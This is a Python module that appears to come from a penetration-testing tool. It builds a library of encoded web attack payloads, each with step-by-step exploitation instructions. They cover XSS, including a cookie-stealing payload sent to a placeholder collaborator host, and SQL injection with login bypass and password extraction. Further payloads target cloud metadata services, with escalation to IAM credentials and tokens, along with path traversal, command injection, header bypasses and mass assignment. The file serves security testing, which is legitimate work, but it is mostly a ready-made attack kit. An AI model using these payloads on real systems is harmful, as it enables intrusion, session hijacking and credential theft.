#!/usr/bin/env python3
"""
Payload Library - Centralized, properly encoded attack payloads.

All payloads are stored as raw strings and encoded on-demand into every
format a real pentester needs. No payload is hardcoded as a pre-encoded
string — encoding is always deterministic and re-derivable.

Supported encodings:
  - url:        %HH percent-encoding (RFC 3986)
  - url_plus:   percent-encoding with + for spaces (form data)
  - double_url: double percent-encoding (%2527 for ')
  - html:       HTML entity encoding (<, >, ", &)
  - unicode:    Unicode escape sequences (\\uXXXX)
  - base64:     Standard base64
  - json:       JSON string escaping
  - raw:        Unencoded original

Usage:
    from lib.payload_library import PayloadLibrary

    xss = PayloadLibrary.xss()
    for p in xss:
        print(p.raw)          # <script>alert(document.domain)</script>
        print(p.url)          # %3Cscript%3Ealert%28document.domain%29%3C%2Fscript%3E
        print(p.html)         # &lt;script&gt;alert(document.domain)&lt;/script&gt;
        print(p.context)      # "Reflected XSS in HTML body"
        print(p.test_steps)   # list of steps to confirm exploitability
"""

import base64
import json
import re
from dataclasses import dataclass, field
from typing import List, Optional
from urllib.parse import quote, quote_plus


# ---------------------------------------------------------------------------
# Payload dataclass
# ---------------------------------------------------------------------------

@dataclass
class Payload:
    """
    A single attack payload with pre-computed encodings.

    All encodings are derived at creation time from the raw string.
    Never store pre-encoded strings — always encode programmatically.
    """
    raw: str            # The original, unencoded payload
    context: str        # Where/how this payload is used
    indicator: str      # Which vulnerability class this tests
    test_steps: List[str] = field(default_factory=list)
    notes: str = ""

    # --- Computed encodings (populated in __post_init__) ---
    url: str = field(init=False, repr=False)
    url_plus: str = field(init=False, repr=False)
    double_url: str = field(init=False, repr=False)
    html: str = field(init=False, repr=False)
    unicode_escape: str = field(init=False, repr=False)
    b64: str = field(init=False, repr=False)
    json_escaped: str = field(init=False, repr=False)

    def __post_init__(self):
        self.url          = quote(self.raw, safe="")
        self.url_plus     = quote_plus(self.raw)
        self.double_url   = quote(quote(self.raw, safe=""), safe="")
        self.html         = _html_encode(self.raw)
        self.unicode_escape = _unicode_escape(self.raw)
        self.b64          = base64.b64encode(self.raw.encode("utf-8")).decode("ascii")
        self.json_escaped = json.dumps(self.raw)[1:-1]  # strip surrounding quotes

    def to_markdown(self) -> str:
        """Format payload as a checklist item with all encodings shown."""
        lines = [
            f"- [ ] **{self.context}**",
            f"  - Raw: `` {self.raw} ``",
            f"  - URL-encoded: `{self.url}`",
            f"  - HTML-encoded: `{self.html}`",
            f"  - Base64: `{self.b64}`",
        ]
        if self.double_url != self.url:
            lines.append(f"  - Double URL-encoded: `{self.double_url}`")
        if self.notes:
            lines.append(f"  - ⚠️ {self.notes}")
        for step in self.test_steps:
            lines.append(f"  - 🔹 {step}")
        return "\n".join(lines)

    def as_table_row(self) -> str:
        """One-line table row for summary tables."""
        raw_trunc = self.raw[:50] + ("…" if len(self.raw) > 50 else "")
        return f"| `{raw_trunc}` | `{self.url[:60]}` | {self.context} |"


# ---------------------------------------------------------------------------
# Encoding helpers (always compute — never store pre-computed)
# ---------------------------------------------------------------------------

def _html_encode(s: str) -> str:
    return (s
            .replace("&", "&amp;")
            .replace("<", "&lt;")
            .replace(">", "&gt;")
            .replace('"', "&quot;")
            .replace("'", "&#x27;"))


def _unicode_escape(s: str) -> str:
    result = []
    for ch in s:
        cp = ord(ch)
        if cp > 127 or ch in '<>"\'&;|`$\\':
            result.append(f"\\u{cp:04x}")
        else:
            result.append(ch)
    return "".join(result)


# ---------------------------------------------------------------------------
# Payload Library — static factory methods
# ---------------------------------------------------------------------------

class PayloadLibrary:
    """
    Centralized security payload library.

    All payloads are defined as RAW strings; encoding is computed on-demand.
    This ensures correct encoding every time and prevents copy-paste encoding errors.

    Methods return List[Payload] — the caller decides which encoding to use.
    """

    @staticmethod
    def xss() -> List[Payload]:
        """Cross-Site Scripting payloads covering the major injection contexts."""
        return [
            Payload(
                raw='<script>alert(document.domain)</script>',
                context="Reflected XSS — HTML body injection",
                indicator="xss",
                test_steps=[
                    "Submit in every string parameter (GET and POST)",
                    "Check if raw `<script>` appears in response body unescaped",
                    "If reflected: open in browser and check if alert fires",
                ],
                notes="Use URL-encoded form for GET parameters; raw for JSON body fields",
            ),
            Payload(
                raw='"><img src=x onerror=alert(document.domain)>',
                context="Reflected XSS — HTML attribute escape",
                indicator="xss",
                test_steps=[
                    "Use when value is reflected inside an HTML attribute (e.g. value='...')",
                    "The \" closes the attribute, > closes the tag, then injects img",
                ],
            ),
            Payload(
                raw="javascript:alert(document.domain)",
                context="XSS — href/src attribute injection",
                indicator="xss",
                test_steps=[
                    "Use in URL parameters that are reflected into href= or src= attributes",
                    "Test link fields, redirect parameters, profile website fields",
                ],
                notes="URL-encoded form required for GET parameter injection",
            ),
            Payload(
                raw="'-alert(document.domain)-'",
                context="XSS — JavaScript string context escape",
                indicator="xss",
                test_steps=[
                    "Use when input is reflected inside a JavaScript string (var x = '...')",
                    "Closes the string, calls alert, reopens string to avoid syntax error",
                ],
            ),
            Payload(
                raw='<img src=x onerror=fetch(`//COLLABORATOR_HOST?c=`+document.cookie)>',
                context="Stored XSS — cookie exfiltration via Burp Collaborator",
                indicator="xss",
                test_steps=[
                    "Replace COLLABORATOR_HOST with your Burp Collaborator domain",
                    "Submit via POST to any stored-content endpoint (notes, bio, comments)",
                    "Retrieve via GET in another session or incognito to trigger execution",
                    "Check Burp Collaborator for incoming DNS/HTTP interactions",
                ],
                notes="This is a POST→GET stored XSS payload. Requires Burp Collaborator.",
            ),
            Payload(
                raw='{{7*7}}',
                context="Server-Side Template Injection (SSTI) probe",
                indicator="injection",
                test_steps=[
                    "If response contains 49, the template engine is evaluating expressions",
                    "Follow up with engine-specific RCE payloads (Jinja2, Twig, Freemarker)",
                ],
                notes="Benign math probe — escalate only if 49 is returned",
            ),
        ]

    @staticmethod
    def sqli() -> List[Payload]:
        """SQL injection payloads — error-based, boolean, and time-based."""
        return [
            Payload(
                raw="'",
                context="SQLi — error-based probe",
                indicator="sqli",
                test_steps=[
                    "Submit as value for every parameter",
                    "Look for SQL error messages, stack traces, or unexpected 500 responses",
                    "If error message contains SQL keywords (syntax, near, ORA-, pg_), SQLi is likely",
                ],
                notes="Single quote is the minimal probe. If it causes an error, escalate.",
            ),
            Payload(
                raw="' OR '1'='1",
                context="SQLi — authentication bypass (string context)",
                indicator="sqli",
                test_steps=[
                    "Use in username/password fields to test login bypass",
                    "Expected safe behaviour: 400 or 'invalid credentials'",
                    "Vulnerable behaviour: successful login as first user in DB",
                ],
                notes="Classic auth bypass. Also try: admin'-- or 1=1--",
            ),
            Payload(
                raw="1 AND SLEEP(5)--",
                context="SQLi — time-based blind (numeric context)",
                indicator="sqli",
                test_steps=[
                    "Use in numeric ID parameters (user_id=1, order_id=42)",
                    "If response takes 5+ seconds, blind SQLi is likely",
                    "For MySQL. Use WAITFOR DELAY '0:0:5' for MSSQL, pg_sleep(5) for PostgreSQL",
                ],
                notes="Measure baseline response time first; compare with injected request",
            ),
            Payload(
                raw="' UNION SELECT NULL--",
                context="SQLi — UNION-based column count probe",
                indicator="sqli",
                test_steps=[
                    "Start with 1 NULL; increment until no error: UNION SELECT NULL,NULL--",
                    "Once column count matches, identify string columns: UNION SELECT 'a',NULL,NULL--",
                    "Then extract: UNION SELECT username,password,NULL FROM users--",
                ],
            ),
            Payload(
                raw="'; WAITFOR DELAY '0:0:5'--",
                context="SQLi — time-based blind (MSSQL string context)",
                indicator="sqli",
                test_steps=[
                    "Use in string parameters on MSSQL targets",
                    "If response delays 5 seconds, blind SQLi confirmed",
                ],
            ),
        ]

    @staticmethod
    def ssrf() -> List[Payload]:
        """SSRF payloads covering internal metadata services and protocol abuse."""
        return [
            Payload(
                raw="http://169.254.169.254/latest/meta-data/",
                context="SSRF — AWS EC2 instance metadata service (IMDSv1)",
                indicator="ssrf",
                test_steps=[
                    "Submit in any URL/webhook/import parameter",
                    "If response contains AWS metadata (ami-id, instance-type, etc.) — SSRF confirmed",
                    "Escalate to IAM credentials: http://169.254.169.254/latest/meta-data/iam/security-credentials/",
                ],
                notes="Only works on AWS EC2 with IMDSv1 enabled. Check for v2 token requirement.",
            ),
            Payload(
                raw="http://metadata.google.internal/computeMetadata/v1/",
                context="SSRF — GCP instance metadata service",
                indicator="ssrf",
                test_steps=[
                    "Requires Metadata-Flavor: Google header — test if server forwards it",
                    "Escalate to: /computeMetadata/v1/instance/service-accounts/default/token",
                ],
            ),
            Payload(
                raw="http://169.254.169.254/metadata/instance?api-version=2021-02-01",
                context="SSRF — Azure instance metadata service",
                indicator="ssrf",
                test_steps=[
                    "Requires Metadata: true header",
                    "Escalate to: /metadata/identity/oauth2/token?api-version=2021-02-01&resource=https://management.azure.com/",
                ],
            ),
            Payload(
                raw="http://127.0.0.1/",
                context="SSRF — localhost loopback access",
                indicator="ssrf",
                test_steps=[
                    "If 200 returned with internal content, SSRF confirmed",
                    "Try common internal ports: :80, :443, :8080, :8443, :9200 (Elasticsearch), :6379 (Redis)",
                    "Try /admin, /actuator, /metrics, /_cat/health (Elasticsearch)",
                ],
                notes="Also try: http://0.0.0.0/, http://[::1]/, http://[::ffff:127.0.0.1]/",
            ),
            Payload(
                raw="http://[::1]/",
                context="SSRF — IPv6 localhost (bypass IP allowlist)",
                indicator="ssrf",
                test_steps=[
                    "Use when 127.0.0.1 is blocked — IPv6 form often bypasses naive allowlists",
                ],
            ),
            Payload(
                raw="file:///etc/passwd",
                context="SSRF — local file read via file:// protocol",
                indicator="ssrf",
                test_steps=[
                    "Submit as URL parameter value",
                    "If response contains root:x:0:0: — file read via SSRF confirmed",
                    "Windows equivalent: file:///C:/Windows/System32/drivers/etc/hosts",
                ],
                notes="Many servers strip file:// — also try: FILE:///etc/passwd",
            ),
            Payload(
                raw="gopher://127.0.0.1:6379/_INFO%0d%0a",
                context="SSRF → Redis — gopher protocol for internal service interaction",
                indicator="ssrf",
                test_steps=[
                    "Use when you need to send arbitrary TCP data to internal services",
                    "If Redis responds, internal Redis is accessible — potential for keys dump / RCE",
                ],
                notes="Gopher support depends on server HTTP library. URL-encode the payload.",
            ),
        ]

    @staticmethod
    def path_traversal() -> List[Payload]:
        """Path traversal payloads with encoding variants."""
        return [
            Payload(
                raw="../../../etc/passwd",
                context="Path traversal — Unix file read (raw)",
                indicator="injection",
                test_steps=[
                    "Submit in filename, path, or template parameters",
                    "If response contains root:x:0:0: — path traversal confirmed",
                    "Windows target: ../../../Windows/System32/drivers/etc/hosts",
                ],
            ),
            Payload(
                raw="..%2F..%2F..%2Fetc%2Fpasswd",
                context="Path traversal — URL-encoded slashes",
                indicator="injection",
                test_steps=[
                    "Use when literal ../ is filtered but URL-decoded before path resolution",
                ],
                notes="This is already URL-encoded. The computed .url field double-encodes — use .raw for GET params",
            ),
            Payload(
                raw="....//....//....//etc/passwd",
                context="Path traversal — double-slash filter bypass",
                indicator="injection",
                test_steps=[
                    "Use when ../ is stripped by WAF (stripping ../ leaves ../ after removal)",
                ],
            ),
            Payload(
                raw="..\\..\\..\\Windows\\System32\\drivers\\etc\\hosts",
                context="Path traversal — Windows backslash variant",
                indicator="injection",
                test_steps=[
                    "Use on Windows targets where backslash is the path separator",
                ],
            ),
        ]

    @staticmethod
    def cmd_injection() -> List[Payload]:
        """Command injection probes — safe probes only, no destructive commands."""
        return [
            Payload(
                raw="; id",
                context="Command injection probe — semicolon separator",
                indicator="injection",
                test_steps=[
                    "Append to any string parameter that might be used in a shell command",
                    "If response contains uid= gid= groups= — command injection confirmed",
                    "Use ping-based OOB for blind: ; ping -c 1 COLLABORATOR_HOST",
                ],
                notes="Safe probe — only runs 'id'. Never use destructive commands during testing.",
            ),
            Payload(
                raw="| id",
                context="Command injection probe — pipe separator",
                indicator="injection",
                test_steps=[
                    "Use when semicolon is filtered",
                    "Also try: || id, && id, `id`, $(id)",
                ],
            ),
            Payload(
                raw="`id`",
                context="Command injection probe — backtick subshell",
                indicator="injection",
                test_steps=[
                    "Use in contexts where backtick evaluation is possible",
                    "Functionally equivalent to $(id) in bash",
                ],
            ),
            Payload(
                raw="; sleep 5",
                context="Command injection — time-based blind probe",
                indicator="injection",
                test_steps=[
                    "Use when output is not reflected in the response",
                    "If response takes 5+ seconds, blind command injection likely",
                    "Confirm with multiple sleeps (10s, 15s) to rule out network latency",
                ],
                notes="Measure baseline first. Do NOT use rm, mkfs, dd or any destructive commands.",
            ),
        ]

    @staticmethod
    def header_bypass() -> List[Payload]:
        """
        Header-based IP bypass payloads.
        These are header name+value pairs, not body payloads.
        """
        return [
            Payload(
                raw="X-Forwarded-For: 127.0.0.1",
                context="IP bypass — X-Forwarded-For spoofing localhost",
                indicator="header_attack",
                test_steps=[
                    "Add this header to any 403 response to test IP-based access control",
                    "If 403 becomes 200, the server trusts this header for IP decisions",
                ],
                notes="Also try: X-Real-IP, True-Client-IP, X-Originating-IP, X-Client-IP",
            ),
            Payload(
                raw="X-Original-URL: /admin",
                context="Path bypass — X-Original-URL rewrite",
                indicator="header_attack",
                test_steps=[
                    "Send GET / with X-Original-URL: /admin on Nginx/Apache configs",
                    "If admin content is returned, path-based ACL is bypassable via this header",
                ],
            ),
            Payload(
                raw="X-HTTP-Method-Override: DELETE",
                context="Method bypass — override via header",
                indicator="header_attack",
                test_steps=[
                    "Use when DELETE/PUT are blocked at the proxy/firewall level",
                    "Send as POST with this header — server may honour the override",
                    "Also try: X-Method-Override, _method (form param)",
                ],
            ),
        ]

    @staticmethod
    def mass_assignment() -> List[Payload]:
        """
        Mass assignment probe fields to inject into request bodies.
        Field names are generic — agent should adapt based on actual response fields.
        """
        return [
            Payload(
                raw='{"is_admin": true}',
                context="Mass assignment — privilege escalation via admin flag",
                indicator="mass_assignment",
                test_steps=[
                    "Add this field to any PATCH/PUT/POST request body",
                    "Follow up with a GET to see if the value was stored",
                    "If GET response shows is_admin: true — mass assignment confirmed",
                ],
                notes="Adapt field name to whatever appears in the response body of this endpoint",
            ),
            Payload(
                raw='{"role": "admin"}',
                context="Mass assignment — role elevation",
                indicator="mass_assignment",
                test_steps=[
                    "Add to request body — check if role is elevated in subsequent requests",
                ],
                notes="Common field names: role, user_role, account_type, permission_level",
            ),
            Payload(
                raw='{"price": 0.01}',
                context="Mass assignment — price manipulation",
                indicator="mass_assignment",
                test_steps=[
                    "Add to checkout/order request body",
                    "Check if the final invoice reflects the manipulated price",
                ],
            ),
            Payload(
                raw='{"verified": true, "email_verified": true}',
                context="Mass assignment — account state bypass",
                indicator="mass_assignment",
                test_steps=[
                    "Add to registration or profile update body",
                    "Check if verification step is bypassed",
                ],
            ),
        ]

    @staticmethod
    def all_for_indicator(indicator: str) -> List[Payload]:
        """Return all payloads relevant to a given indicator/category."""
        mapping = {
            "xss":            PayloadLibrary.xss,
            "sqli":           PayloadLibrary.sqli,
            "injection":      lambda: PayloadLibrary.sqli() + PayloadLibrary.cmd_injection() + PayloadLibrary.path_traversal() + PayloadLibrary.xss(),
            "ssrf":           PayloadLibrary.ssrf,
            "header_attack":  PayloadLibrary.header_bypass,
            "mass_assignment": PayloadLibrary.mass_assignment,
        }
        factory = mapping.get(indicator.lower())
        return factory() if factory else []

    @staticmethod
    def format_payload_table(payloads: List[Payload]) -> str:
        """Format a list of payloads as a compact markdown table."""
        lines = [
            "| Raw Payload | URL-Encoded | Context |",
            "|------------|-------------|---------|",
        ]
        for p in payloads:
            raw_trunc = p.raw[:45] + ("…" if len(p.raw) > 45 else "")
            url_trunc = p.url[:55] + ("…" if len(p.url) > 55 else "")
            lines.append(f"| `{raw_trunc}` | `{url_trunc}` | {p.context} |")
        return "\n".join(lines)
